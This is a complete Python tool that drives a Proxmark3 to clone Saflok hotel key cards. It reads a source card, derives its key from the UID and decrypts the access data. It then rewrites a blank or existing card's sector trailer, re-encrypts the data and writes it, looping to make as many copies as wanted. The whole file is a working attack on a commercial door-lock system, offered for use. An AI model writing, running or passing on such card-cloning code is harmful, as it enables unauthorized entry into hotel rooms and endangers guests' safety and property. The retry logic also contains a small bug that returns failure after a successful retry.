#!/usr/bin/env python3
"""
Proxmark3 Saflok Card Cloning Script (Iceman/RRG Edition)

This script uses the Proxmark3 with Iceman/RRG firmware to:
1. Read a source Saflok card and decrypt its data using native Saflok commands
2. Request a new blank card
3. Read the new card's UID
4. Re-encrypt the Saflok data using the new card's UID
5. Write the encrypted data to the new card

Requirements:
- Proxmark3 with Iceman/RRG firmware
- proxmark3 client (pm3) at ~/proxmark3/pm3
- A source Saflok card to clone
- A blank MIFARE Classic 1K card (regular, not magic)

Usage:
    python3 proxmark_clone_saflok.py [path_to_pm3_client]
    
Default pm3 client path: ~/proxmark3/pm3
"""

import subprocess
import sys
import os
import time
import re
from typing import Dict, Optional, Tuple

# Import our Saflok parser functions
from saflok_parser import (
    generate_saflok_key, decrypt_card, encrypt_card, 
    encode_saflok_data, BASIC_ACCESS_BYTE_NUM, saflok_parse
)


class Proxmark3Controller:
    """Controller for Proxmark3 operations with Iceman/RRG firmware."""
    
    def __init__(self, pm3_client=None):
        """
        Initialize Proxmark3 controller.
        
        Args:
            pm3_client: Path to proxmark3 client executable (default: ~/proxmark3/pm3)
        """
        if pm3_client is None:
            # Default to Iceman/RRG location
            pm3_client = os.path.expanduser("~/proxmark3/pm3")
        else:
            pm3_client = os.path.expanduser(pm3_client)
        
        self.pm3_client = pm3_client
        self.is_iceman = True  # Assume Iceman/RRG firmware
        self.check_proxmark3()
    
    def check_proxmark3(self):
        """Check if Proxmark3 client is available."""
        try:
            result = subprocess.run(
                [self.pm3_client, "--help"],
                capture_output=True,
                timeout=5
            )
            if result.returncode != 0:
                print(f"Warning: Proxmark3 client returned non-zero exit code")
        except FileNotFoundError:
            print(f"ERROR: Proxmark3 client '{self.pm3_client}' not found!")
            print("Please install proxmark3 or provide the correct path.")
            sys.exit(1)
        except subprocess.TimeoutExpired:
            print(f"Warning: Proxmark3 client timed out on help command")
    
    def run_command(self, command: str, timeout=30) -> str:
        """
        Run a Proxmark3 command and return the output.
        
        Args:
            command: Command to run (without 'hf mf' prefix)
            timeout: Command timeout in seconds
            
        Returns:
            Command output as string
        """
        try:
            # Run command using -c flag for direct command execution
            result = subprocess.run(
                [self.pm3_client, "-c", command],
                capture_output=True,
                text=True,
                timeout=timeout
            )
            return result.stdout + result.stderr
        except subprocess.TimeoutExpired:
            print(f"ERROR: Command timed out: {command}")
            return ""
        except Exception as e:
            print(f"ERROR running command: {e}")
            return ""
    
    def read_card_uid(self) -> Optional[bytes]:
        """
        Read UID from a MIFARE Classic card.
        
        Returns:
            4-byte UID or None if failed
        """
        print("Reading card UID...")
        output = self.run_command("hf 14a info")
        
        # Parse UID from output
        # Looking for lines like: "UID : 12 34 56 78"
        uid_match = re.search(r'UID\s*:\s*([0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2})', output)
        
        if uid_match:
            uid_str = uid_match.group(1).replace(' ', '')
            uid = bytes.fromhex(uid_str)
            print(f"UID: {' '.join(f'{b:02X}' for b in uid)}")
            return uid
        else:
            print("ERROR: Could not read UID from card")
            return None
    
    def read_block(self, block_num: int, key: bytes, key_type='A') -> Optional[bytes]:
        """
        Read a block from MIFARE Classic card (Iceman/RRG syntax).
        
        Args:
            block_num: Block number to read (0-63)
            key: 6-byte key
            key_type: 'A' or 'B'
            
        Returns:
            16-byte block data or None if failed
        """
        key_hex = ''.join(f'{b:02X}' for b in key)
        key_flag = "-a" if key_type == 'A' else "-b"
        command = f"hf mf rdbl --blk {block_num} {key_flag} -k {key_hex}"
        output = self.run_command(command)
        
        # Parse block data from Iceman output
        # Looking for lines like: "[=]   1 | 99 C0 99 56 06 69 13 65 60 E3 D7 54 B6 AD 3D D4 | ...V.i.e`..T..=."
        # Format: [=]  <block_num> | <16 hex bytes with spaces> | <ascii>
        block_match = re.search(r'\[\=\]\s+\d+\s+\|\s+([0-9A-Fa-f\s]{47})\s+\|', output)
        
        if block_match:
            block_str = block_match.group(1).replace(' ', '')
            if len(block_str) == 32:  # 16 bytes = 32 hex chars
                return bytes.fromhex(block_str)
        
        return None
    
    def write_block(self, block_num: int, data: bytes, key: bytes, key_type='A') -> bool:
        """
        Write a block to MIFARE Classic card (Iceman/RRG syntax).
        
        Args:
            block_num: Block number to write (0-63)
            data: 16-byte data to write
            key: 6-byte key
            key_type: 'A' or 'B'
            
        Returns:
            True if successful
        """
        if len(data) != 16:
            print(f"ERROR: Block data must be 16 bytes, got {len(data)}")
            return False
        
        key_hex = ''.join(f'{b:02X}' for b in key)
        data_hex = ''.join(f'{b:02X}' for b in data)
        key_flag = "-a" if key_type == 'A' else "-b"
        
        # Add --force for block 3 (sector trailer)
        force_flag = " --force" if block_num % 4 == 3 else ""
        
        command = f"hf mf wrbl --blk {block_num} {key_flag} -k {key_hex} -d {data_hex}{force_flag}"
        output = self.run_command(command)
        
        # Check for success indicators in Iceman output
        if "success" in output.lower() or "write" in output.lower() and "ok" in output.lower():
            return True
        elif "error" in output.lower() or "fail" in output.lower():
            return False
        else:
            # If unclear, try to verify by reading back
            read_data = self.read_block(block_num, key, key_type)
            return read_data == data
    
    def erase_block(self, block_num: int, key: bytes, key_type='A') -> bool:
        """
        Erase a block (write zeros).
        
        Args:
            block_num: Block number to erase
            key: 6-byte key
            key_type: 'A' or 'B'
            
        Returns:
            True if successful
        """
        zero_data = bytes(16)
        return self.write_block(block_num, zero_data, key, key_type)
    
    def saflok_dump(self) -> Optional[str]:
        """
        Use Iceman's native Saflok dump command.
        
        Returns:
            Raw output from the dump command or None if failed
        """
        if self.is_iceman:
            print("Using Iceman/RRG native Saflok dump command...")
            command = "hf mf saflok dump"
            output = self.run_command(command)
            return output
        return None
    
    def saflok_clone(self) -> Optional[str]:
        """
        Use Iceman's native Saflok clone command.
        
        Returns:
            Raw output from the clone command or None if failed
        """
        if self.is_iceman:
            print("Using Iceman/RRG native Saflok clone command...")
            command = "hf mf saflok clone"
            output = self.run_command(command)
            return output
        return None


def read_saflok_card(pm3: Proxmark3Controller) -> Tuple[Optional[bytes], Optional[bytes]]:
    """
    Read and decrypt a Saflok card.
    
    Args:
        pm3: Proxmark3 controller
        
    Returns:
        Tuple of (UID, decrypted_bytes) or (None, None) if failed
    """
    print("\n" + "=" * 70)
    print("STEP 1: Reading source Saflok card")
    print("=" * 70)
    print("Please place the SOURCE Saflok card on the Proxmark3 antenna...")
    input("Press Enter when ready...")
    
    # Read UID with retries
    uid = None
    attempt = 0
    
    while not uid:
        attempt += 1
        print(f"\nAttempt {attempt}: Reading source card UID...")
        uid = pm3.read_card_uid()
        
        if uid:
            print(f"✓ UID: {' '.join(f'{b:02X}' for b in uid)}")
            break
        
        print("⚠ Could not read card UID")
        print("\nTips for better card positioning:")
        print("  • Place card flat on the antenna")
        print("  • Center the card over the antenna coil")
        print("  • Try rotating the card 90 degrees")
        print("  • Move card slightly up/down or left/right")
        
        retry = input(f"\nTry again? (yes/no) [yes]: ").strip().lower()
        if retry and retry not in ['yes', 'y', '']:
            print("Aborting...")
            return None, None
    
    if not uid:
        return None, None
    
    # Generate key from UID
    key = generate_saflok_key(uid)
    print(f"✓ Generated key: {' '.join(f'{b:02X}' for b in key)}")
    
    # Read blocks 1 and 2 (contain Saflok data) with retries
    print("\nReading card data blocks...")
    block1 = None
    block2 = None
    attempt = 0
    
    while not (block1 and block2):
        attempt += 1
        if attempt > 1:
            print(f"\nAttempt {attempt}: Retrying block read...")
            retry = input("Press Enter to retry (or 'no' to abort): ").strip().lower()
            if retry == 'no':
                print("\n✗ Aborting card read")
                return None, None
        
        block1 = pm3.read_block(1, key, 'A')
        block2 = pm3.read_block(2, key, 'A')
        
        if block1 and block2:
            break
        
        print("⚠ Failed to read blocks. Please adjust card position.")
    
    print(f"✓ Block 1: {' '.join(f'{b:02X}' for b in block1)}")
    print(f"✓ Block 2: {' '.join(f'{b:02X}' for b in block2)}")
    
    # Extract and decrypt basic access data
    basic_access = bytearray(BASIC_ACCESS_BYTE_NUM)
    basic_access[:16] = block1
    basic_access[16] = block2[0]
    
    print(f"\nEncrypted data: {' '.join(f'{b:02X}' for b in basic_access)}")
    
    decrypted = decrypt_card(basic_access, BASIC_ACCESS_BYTE_NUM)
    print(f"Decrypted data:  {' '.join(f'{b:02X}' for b in decrypted)}")
    
    # Parse the decrypted data
    blocks = {1: block1, 2: block2}
    parsed_output = saflok_parse(uid, blocks)
    
    if parsed_output:
        print("\n" + "=" * 70)
        print("Source Card Information:")
        print("=" * 70)
        print(parsed_output)
    
    # Return UID and decrypted data
    return uid, decrypted


def clone_to_new_card(pm3: Proxmark3Controller, source_decrypted: bytes) -> bool:
    """
    Clone Saflok data to a new card (works with blank or existing Saflok cards).
    
    Args:
        pm3: Proxmark3 controller
        source_decrypted: Decrypted data from source card
        
    Returns:
        True if successful
    """
    print("\n" + "=" * 70)
    print("STEP 2: Preparing target card")
    print("=" * 70)
    print("Please REMOVE the source card and place the TARGET card")
    print("(blank or existing Saflok card) on the Proxmark3 antenna...")
    input("Press Enter when ready...")
    
    # Try to read new card UID with retries
    new_uid = None
    attempt = 0
    
    while not new_uid:
        attempt += 1
        print(f"\nAttempt {attempt}: Reading target card UID...")
        new_uid = pm3.read_card_uid()
        
        if new_uid:
            break
        
        print("⚠ Could not read card UID")
        print("\nTips for better card positioning:")
        print("  • Place card flat on the antenna")
        print("  • Center the card over the antenna coil")
        print("  • Try rotating the card 90 degrees")
        print("  • Move card slightly up/down or left/right")
        print("  • Make sure there's no metal nearby")
        print("  • Card should be within 1-2cm of the antenna")
        
        retry = input(f"\nTry again? (yes/no) [yes]: ").strip().lower()
        if retry and retry not in ['yes', 'y', '']:
            print("Aborting clone operation")
            return False
    
    print(f"\n✓ Target card UID: {' '.join(f'{b:02X}' for b in new_uid)}")
    
    # Generate key for new card
    new_key = generate_saflok_key(new_uid)
    print(f"✓ Target card key: {' '.join(f'{b:02X}' for b in new_key)}")
    
    # Try to determine which key to use (new key, or default key for blank cards)
    # We'll try the new key first (in case it's already a Saflok card),
    # then fall back to default key
    default_key = bytes.fromhex('FFFFFFFFFFFF')
    
    print("\n" + "=" * 70)
    print("STEP 3: Detecting card type and writing keys")
    print("=" * 70)
    
    # Try to read block 1 with new key (if it's already a Saflok card)
    print("Testing if card is already a Saflok card...")
    test_block = pm3.read_block(1, new_key, 'A')
    
    current_key = new_key if test_block else None
    
    # If that didn't work, try default key (blank card)
    if not current_key:
        print("Testing with default key (blank card)...")
        test_block = pm3.read_block(1, default_key, 'A')
        current_key = default_key if test_block else None
    
    if not current_key:
        print("\n⚠ Cannot authenticate with card using either Saflok key or default key")
        print("\nThe card may need repositioning. Trying again...")
        
        attempt = 0
        while not current_key:
            attempt += 1
            print(f"\nAttempt {attempt}: Please adjust card position...")
            retry = input("Press Enter to retry (or 'no' to abort): ").strip().lower()
            if retry == 'no':
                print("\n✗ Aborting - cannot authenticate with card")
                return False
            
            # Try both keys again
            test_block = pm3.read_block(1, new_key, 'A')
            if test_block:
                current_key = new_key
                print("✓ Authentication successful with Saflok key!")
                break
            
            test_block = pm3.read_block(1, default_key, 'A')
            if test_block:
                current_key = default_key
                print("✓ Authentication successful with default key!")
                break
            
            print("⚠ Still cannot authenticate. Try repositioning the card.")
        return False
    
    if current_key == new_key:
        print("✓ Card is already a Saflok card - will overwrite data")
    else:
        print("✓ Card is blank - will initialize as Saflok card")
    
    # Write sector trailer for sector 0 (block 3) if needed
    # Format: KeyA (6 bytes) | Access Bits (4 bytes) | KeyB (6 bytes)
    # Saflok uses the same key for both A and B
    # Access bits: 78 77 88 (standard Saflok configuration)
    sector0_trailer = new_key + bytes.fromhex('78778800') + new_key
    
    if current_key != new_key:
        print("\nWriting sector 0 trailer (block 3)...")
        if not pm3.write_block(3, sector0_trailer, current_key, 'A'):
            print("ERROR: Failed to write sector 0 trailer")
            return False
        print("✓ Sector 0 trailer written")
        # Update current_key since we just changed it
        current_key = new_key
    else:
        print("\nSector 0 already has correct Saflok keys")
    
    # Re-encrypt the data with the new card's key
    print("\n" + "=" * 70)
    print("STEP 4: Re-encrypting data for target card")
    print("=" * 70)
    
    print(f"Source decrypted: {' '.join(f'{b:02X}' for b in source_decrypted)}")
    
    encrypted_for_new = encrypt_card(source_decrypted, BASIC_ACCESS_BYTE_NUM)
    
    if not encrypted_for_new:
        print("ERROR: Failed to encrypt data for new card")
        return False
    
    print(f"New encrypted:    {' '.join(f'{b:02X}' for b in encrypted_for_new)}")
    
    # Split encrypted data into blocks
    new_block1 = encrypted_for_new[:16]
    new_block2_byte0 = encrypted_for_new[16]
    # Block 2 should have the rest as zeros (or preserve other data)
    new_block2 = bytes([new_block2_byte0]) + bytes(15)
    
    print("\n" + "=" * 70)
    print("STEP 5: Writing encrypted data to target card")
    print("=" * 70)
    
    # Write block 1 (use current_key which is now the new_key)
    print("Writing block 1...")
    if not pm3.write_block(1, new_block1, new_key, 'A'):
        print("ERROR: Failed to write block 1")
        return False
    print("✓ Block 1 written")
    
    # Write block 2
    print("Writing block 2...")
    if not pm3.write_block(2, new_block2, new_key, 'A'):
        print("ERROR: Failed to write block 2")
        return False
    print("✓ Block 2 written")
    
    print("\n" + "=" * 70)
    print("STEP 6: Verifying cloned card")
    print("=" * 70)
    
    # Verify by reading back and decrypting
    verify_block1 = pm3.read_block(1, new_key, 'A')
    verify_block2 = pm3.read_block(2, new_key, 'A')
    
    if not verify_block1 or not verify_block2:
        print("ERROR: Failed to verify written data")
        return False
    
    # Decrypt and compare
    verify_basic_access = bytearray(BASIC_ACCESS_BYTE_NUM)
    verify_basic_access[:16] = verify_block1
    verify_basic_access[16] = verify_block2[0]
    
    verify_decrypted = decrypt_card(verify_basic_access, BASIC_ACCESS_BYTE_NUM)
    
    print(f"Original decrypted: {' '.join(f'{b:02X}' for b in source_decrypted)}")
    print(f"Cloned decrypted:   {' '.join(f'{b:02X}' for b in verify_decrypted)}")
    
    if verify_decrypted == source_decrypted:
        print("\n✓ VERIFICATION SUCCESSFUL! Card data matches.")
        
        # Parse and display cloned card info
        blocks = {1: verify_block1, 2: verify_block2}
        parsed_output = saflok_parse(new_uid, blocks)
        
        if parsed_output:
            print("\n" + "=" * 70)
            print("Cloned Card Information:")
            print("=" * 70)
            print(parsed_output)
        
        return True
    else:
        print("\n✗ VERIFICATION FAILED! Decrypted data does not match.")
        return False


def main():
    """Main entry point."""
    print("=" * 70)
    print("Proxmark3 Saflok Card Cloning Tool (Iceman/RRG Edition)")
    print("=" * 70)
    print()
    print("This script will:")
    print("1. Read and decrypt a source Saflok card")
    print("2. Request a target card (blank or existing Saflok card)")
    print("3. Re-encrypt the data using the target card's UID")
    print("4. Write the encrypted data to the target card")
    print("5. Verify the cloned card")
    print()
    print("Requirements:")
    print("- Proxmark3 with Iceman/RRG firmware")
    print("- pm3 client at ~/proxmark3/pm3")
    print("- Source Saflok card")
    print("- Target card (blank MIFARE Classic 1K or existing Saflok card)")
    print()
    
    # Check for proxmark3 client path
    pm3_client = None  # Will use default ~/proxmark3/pm3
    
    # Allow user to specify custom client path
    if len(sys.argv) > 1:
        pm3_client = sys.argv[1]
        print(f"Using custom Proxmark3 client: {pm3_client}")
    else:
        default_path = os.path.expanduser("~/proxmark3/pm3")
        print(f"Using default Proxmark3 client: {default_path}")
    
    try:
        # Initialize Proxmark3 controller
        pm3 = Proxmark3Controller(pm3_client)
        
        # Step 1: Read source card (only once)
        source_uid, source_decrypted = read_saflok_card(pm3)
        
        if not source_uid or not source_decrypted:
            print("\nFailed to read source card. Exiting.")
            sys.exit(1)
        
        # Clone loop - can clone to multiple cards
        cards_cloned = 0
        
        while True:
            # Ask user to confirm before proceeding (default to yes)
            print("\n" + "=" * 70)
            if cards_cloned == 0:
                response = input("Proceed with cloning to target card? (yes/no) [yes]: ").strip().lower()
            else:
                response = input(f"Clone to another card? ({cards_cloned} card(s) cloned so far) (yes/no) [yes]: ").strip().lower()
            
            # Default to yes if empty input
            if response == '' or response in ['yes', 'y']:
                # Step 2: Clone to new card
                success = clone_to_new_card(pm3, source_decrypted)
                
                if success:
                    cards_cloned += 1
                    print("\n" + "=" * 70)
                    print(f"✓ CLONING COMPLETED SUCCESSFULLY! (Card {cards_cloned})")
                    print("=" * 70)
                    print("\nThe target card has been programmed with the Saflok data.")
                    print("The card is now ready to use.")
                else:
                    print("\n" + "=" * 70)
                    print("✗ CLONING FAILED")
                    print("=" * 70)
                    print("\nThe cloning process encountered errors.")
                    print("You can try again with another card.")
            else:
                # User said no
                if cards_cloned > 0:
                    print(f"\n✓ Session complete! Successfully cloned {cards_cloned} card(s).")
                else:
                    print("\nCloning cancelled.")
                sys.exit(0)
            
    except KeyboardInterrupt:
        print("\n\nOperation cancelled by user.")
        sys.exit(1)
    except Exception as e:
        print(f"\n\nERROR: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()
